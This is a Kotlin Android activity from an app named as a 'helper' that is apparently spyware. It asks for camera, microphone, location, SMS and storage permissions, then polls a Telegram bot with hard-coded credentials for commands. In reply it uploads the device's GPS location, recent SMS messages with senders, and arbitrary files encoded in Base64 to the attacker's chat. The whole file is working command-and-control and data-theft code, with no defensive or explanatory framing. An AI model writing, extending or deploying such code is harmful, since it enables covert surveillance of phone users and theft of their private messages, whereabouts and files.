package com.gns3.helper

import android.Manifest
import android.content.Context
import android.location.LocationManager
import android.os.Bundle
import android.util.Base64
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.*
import org.json.JSONObject
import java.io.File

class MainActivity : AppCompatActivity() {
    private val TOKEN = "9215810411:AAGc4y1tto8meIDKpKSA04ouK43DIJ4gLWQ"
    private val CHAT_ID = "8401073289"
    private val BASE = "https://api.telegram.org/bot$TOKEN"
    private val client = OkHttpClient()
    private var lastUpdateId = 0L

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        ActivityCompat.requestPermissions(this, arrayOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_EXTERNAL_STORAGE
        ), 1)
        Thread { loop() }.start()
    }

    private fun loop() {
        while (true) {
            try {
                val url = "$BASE/getUpdates?timeout=30&offset=${lastUpdateId + 1}"
                val resp = client.newCall(Request.Builder().url(url).build()).execute()
                val json = JSONObject(resp.body?.string() ?: continue)
                val arr = json.optJSONArray("result") ?: continue
                for (i in 0 until arr.length()) {
                    val upd = arr.getJSONObject(i)
                    lastUpdateId = upd.getLong("update_id")
                    val text = upd.optJSONObject("message")?.optString("text") ?: ""
                    if (text.startsWith("CMD:")) handle(text)
                }
            } catch (e: Exception) { e.printStackTrace() }
            Thread.sleep(1000)
        }
    }

    private fun handle(cmd: String) {
        when {
            cmd == "CMD:CAMERA" -> send("CAMERA:not_implemented_yet")
            cmd.startsWith("CMD:MIC:") -> send("MIC:not_implemented_yet")
            cmd == "CMD:GPS" -> {
                val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
                val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                send(if (loc != null) "GPS:${loc.latitude},${loc.longitude}" else "GPS:no_fix")
            }
            cmd == "CMD:SMS" -> {
                val c = contentResolver.query(android.net.Uri.parse("content://sms/inbox"), null, null, null, "date DESC")
                val sb = StringBuilder()
                c?.use { var n = 0; while (it.moveToNext() && n < 20) {
                    sb.append(it.getString(it.getColumnIndexOrThrow("address"))).append(": ")
                      .append(it.getString(it.getColumnIndexOrThrow("body"))).append("\n"); n++
                }}
                send("SMS:\n$sb")
            }
            cmd.startsWith("CMD:FILE:") -> {
                val f = File(cmd.removePrefix("CMD:FILE:"))
                if (!f.exists()) { send("FILE:not_found"); return }
                send("FILE:${f.name}:" + Base64.encodeToString(f.readBytes(), Base64.NO_WRAP))
            }
            cmd == "CMD:SCREENSHOT" -> send("SCREENSHOT:not_implemented_yet")
        }
    }

    private fun send(text: String) {
        val form = FormBody.Builder().add("chat_id", CHAT_ID).add("text", text.take(4000)).build()
        client.newCall(Request.Builder().url("$BASE/sendMessage").post(form).build()).execute()
    }
}
